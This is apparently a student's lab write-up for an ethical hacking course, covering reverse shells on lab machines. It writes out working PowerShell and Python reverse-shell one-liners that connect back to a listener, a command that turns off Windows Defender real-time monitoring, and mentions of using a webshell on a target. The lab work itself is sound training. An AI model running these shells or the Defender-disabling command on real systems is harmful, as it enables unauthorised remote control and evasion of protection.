# Reverse Shells ... Let's Do It!!!!!!

Bash Reverse Shell on Linux

1. Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.

2. Determine your DHCP address for your kali vm's eth0

3. On Kali, Create a nc listener on 4449/tcp

4. On Rocky Use a native bash reverse shell to connect back to your listener

5. Interact with sec335-rocky over your kali nc session.

**Commands and Results:**

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/6d552d53-dfae-41d3-b6da-fd7e9c3914d2)

**Deliverable 1:** Run wireshark, create a capture filter on 4449/tcp and capture a command or two entered through the nc session. Provide a screenshot showing the followed tcp stream, similar to the screenshot below.


![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/273d8677-e441-43bb-b883-7d026e8543bb)

**Deliverable 2.** Try this out on Pippen by leveraging an uploaded webshell or reverse shell on pippen to run a similar command to connect back to a listener. You may need to upload a small shell script to make this happen, particularly if you are using the simple-backdoor.php script. Provide a screenshot similar to the one below that shows you invoking the reverse shell on the target via curl or your web browser and catching the connection on your kali box.

Below is the commands I used to set up the nc session by using the Weevely webshell in order to execute the bash reverse shell on the target aka pippin:

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/acf2db53-04bf-43a8-930d-a18012292b2a)

**Deliverable 3.** Access your windows VM. Provide a screenshot similar to the one below that shows the unsuccessful execution of powershell via cmd.exe followed by the successful reverse shell after you figure out how to turn off Windows Defender.

To turn off the Windows Defender on your windows box run with admin privileges and use the command in Powershell:

          Set-MpPreference -DisableRealtimeMonitoring $true

Then here is the command for the nc session:

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.114',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/e1dd1c70-d4d6-4e72-b243-263f665a227b)

**Deliverable 4.** Hit the internet, see if you can create a python2,3 or php reverse shell on any of the linux targets. Provide a screenshot similar to the one below as well as the full text of the command used and the results of the id command invoked on the rocky through the reverse shell.

This is the Python reverse shell that I found online and modified it by using my ipaddress and port number for this:

`python3 -c "import sys, socket, os, pty;s=socket.socket(socket.AF_INET, socket.SOCK_STREAM);s.connect(('10.0.17.103',4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash');"`

Results from the python reverse shell I found online and the rest of the nc session commands below:

![image](https://github.com/IronMansDaughter/Eth-Hack---335/assets/90567442/2d32599f-62ec-4c5a-9793-88741d347c00)

# Reflection:

In Lab 8.2, I explored reverse shells, a crucial concept in cybersecurity, focusing on establishing command and control channels between attackers and targets. Beginning with Bash reverse shells on a Rocky 8.5 Linux server, I emphasized the use of native tools for penetration testing, followed by traffic analysis using Wireshark to capture commands exchanged during sessions. Transitioning to Windows, I encountered challenges posed by Microsoft Defender, necessitating methods to bypass it for PowerShell reverse shells. I also ended up creating Python and PHP reverse shells on Linux targets, providing insights into diverse techniques. 